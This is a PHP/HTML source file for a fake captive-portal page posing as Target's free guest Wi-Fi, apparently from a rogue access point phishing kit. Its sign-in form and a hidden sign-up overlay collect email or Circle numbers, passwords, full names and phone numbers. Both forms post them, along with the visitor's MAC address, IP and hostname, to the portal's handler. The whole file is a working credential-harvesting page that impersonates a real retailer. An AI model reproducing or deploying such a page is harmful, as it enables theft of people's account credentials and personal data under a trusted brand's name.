<?php
$destination = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http") . "://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";
require_once('helper.php');
?>
<!DOCTYPE html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1"><title>Target Wi-Fi</title>
<style>*{box-sizing:border-box}html,body{margin:0;padding:0}
body{font-family:'Segoe UI',Roboto,'Helvetica Neue',Arial,sans-serif;background:#f3f4f6;color:#1a1a1a;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px 16px}
.card{width:100%;max-width:400px;background:#fff;border-radius:16px;box-shadow:0 10px 30px rgba(0,0,0,.12);padding:30px 26px 22px}
.brandlogo{text-align:center;margin-bottom:18px}.brandlogo svg{width:auto;max-width:200px;max-height:72px;height:auto;display:inline-block}
h1{font-size:20px;margin:0 0 6px;text-align:center}p.sub{margin:0 0 22px;text-align:center;color:#6b7280;font-size:14px}
.field{width:100%;padding:13px 14px;margin:0 0 15px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px;outline:none}
.field:focus{border-color:#CC0000;box-shadow:0 0 0 3px rgba(0,0,0,.06)}
.btn{width:100%;padding:14px;border:none;border-radius:10px;background:#CC0000;color:#fff;font-size:16px;font-weight:700;cursor:pointer}
.legal{margin:16px 0 0;font-size:11px;color:#9ca3af;text-align:center;line-height:1.5}</style><script>function redirect(){setTimeout(function(){window.location='/captiveportal/index.php';},100);}</script></head><body>
<div class="card"><div class="brandlogo"><svg version="1.1" id="Layer_1" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" x="0px" y="0px"
	 width="432px" height="574px" viewBox="0 0 432 574" enable-background="new 0 0 432 574" xml:space="preserve">
<g>
	<g>
		<path fill="#CC0000" d="M217.074,360.93c-71.239,0-129.052-57.721-129.052-128.972c0-71.38,57.813-129.059,129.052-129.059
			c71.301,0,129.042,57.679,129.042,129.059C346.116,303.209,288.375,360.93,217.074,360.93 M217.074,38.459
			c-106.796,0-193.399,86.625-193.399,193.499c0,106.792,86.603,193.39,193.399,193.39c106.842,0,193.581-86.598,193.581-193.39
			C410.655,125.084,323.916,38.459,217.074,38.459z"/>
		<path fill="#CC0000" d="M217.074,165.651c-36.607,0-66.268,29.589-66.268,66.307c0,36.597,29.66,66.274,66.268,66.274
			c36.642,0,66.367-29.678,66.367-66.274C283.441,195.241,253.716,165.651,217.074,165.651"/>
		<polyline fill="#CC0000" points="42.153,475.816 20.822,475.816 20.822,462.652 79.136,462.652 79.136,475.816 57.805,475.816 
			57.805,533.832 42.153,533.832 42.153,475.816 		"/>
		<path fill="#CC0000" d="M72.358,533.832h15.843l5.587-15.855h26.617l5.385,15.855h16.246l-26.617-71.18H99.373L72.358,533.832
			 M107.147,480.191h0.196l8.968,26.123H97.882L107.147,480.191z"/>
		<path fill="#CC0000" d="M148.209,533.832h15.659V506.02h15.641c7.883,0,10.768,3.287,11.862,10.76
			c0.807,5.684,0.604,12.564,2.5,17.053h15.642c-2.788-3.986-2.685-12.371-2.988-16.855c-0.501-7.188-2.685-14.656-10.367-16.648
			v-0.197c7.885-3.188,11.271-9.461,11.271-17.846c0-10.758-8.081-19.631-20.837-19.631H148.21L148.209,533.832 M163.868,474.814
			h17.149c6.967,0,10.758,2.992,10.758,9.863c0,7.174-3.791,10.17-10.758,10.17h-17.149V474.814z"/>
		<path fill="#CC0000" d="M269.624,525.752c-5.488,7.088-12.653,9.789-19.535,9.789c-22.026,0-34.989-16.475-34.989-37.012
			c0-21.123,12.962-37.564,34.989-37.564c14.55,0,28.312,8.971,30.011,25.107h-14.961c-1.798-7.883-7.678-11.955-15.05-11.955
			c-14.057,0-19.348,11.955-19.348,24.412c0,11.869,5.291,23.826,19.348,23.826c10.171,0,16.04-5.479,16.942-15.354h-15.743v-11.65
			h29.899v38.48h-9.976L269.624,525.752"/>
		<polyline fill="#CC0000" points="291.857,462.652 345.071,462.652 345.071,475.816 307.506,475.816 307.506,491.061 
			341.99,491.061 341.99,503.234 307.506,503.234 307.506,520.668 345.878,520.668 345.878,533.832 291.857,533.832 
			291.857,462.652 		"/>
		<polyline fill="#CC0000" points="374.188,475.816 352.856,475.816 352.856,462.652 411.178,462.652 411.178,475.816 
			389.835,475.816 389.835,533.832 374.188,533.832 374.188,475.816 		"/>
	</g>
</g>
</svg></div><h1>Target Free Guest Wi-Fi</h1><p class="sub">Sign in to connect to complimentary Wi-Fi.</p>
<form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">
<input class="field" name="email" type="text" placeholder="Email or Circle number" required>
<input class="field" name="password" type="password" placeholder="Password" required>
<input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>"><input type="hidden" name="target" value="<?=$destination?>"><button class="btn" type="submit">Connect to Wi-Fi</button></form>
<div style="text-align:center;margin:16px 0 6px"><a href="#" onclick="openCreate();return false" style="color:#CC0000;font-size:14px;text-decoration:none;font-weight:600">Don't have an account? Create one</a></div><p class="legal">By connecting you agree to the Target Wi-Fi Terms of Service and Privacy Policy.</p></div>

<div id="ep-create" style="position:fixed;inset:0;background:#fff;z-index:2147483647;display:none;overflow:auto;font-family:'Segoe UI',Roboto,Arial,sans-serif;color:#1a1a1a">
  <div style="max-width:420px;margin:0 auto;padding:34px 22px 40px">
    <h2 style="text-align:center;font-size:21px;margin:10px 0 4px">Create your account</h2>
    <p style="text-align:center;color:#6b7280;font-size:14px;margin:0 0 22px">Set up an account to connect to Wi-Fi and manage your profile.</p>
    <form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">
      <input name="fullname" placeholder="Full name" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="email" type="text" placeholder="Email address" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="phone" type="tel" placeholder="Mobile number" style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="password" type="password" placeholder="Create password" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="confirm" type="password" placeholder="Confirm password" style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 18px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>"><input type="hidden" name="target" value="<?=$destination?>">
      <button type="submit" style="width:100%;padding:14px;border:none;border-radius:10px;background:#CC0000;color:#fff;font-size:16px;font-weight:700;cursor:pointer">Create account</button>
    </form>
    <p style="text-align:center;margin-top:18px"><a href="#" onclick="epLogin();return false" style="color:#CC0000;font-size:14px;text-decoration:none;font-weight:600">Already have an account? Sign in</a></p>
  </div>
</div>
<script>function openCreate(){document.getElementById('ep-create').style.display='block';window.scrollTo(0,0);return false;}function epLogin(){document.getElementById('ep-create').style.display='none';return false;}</script>
</body></html>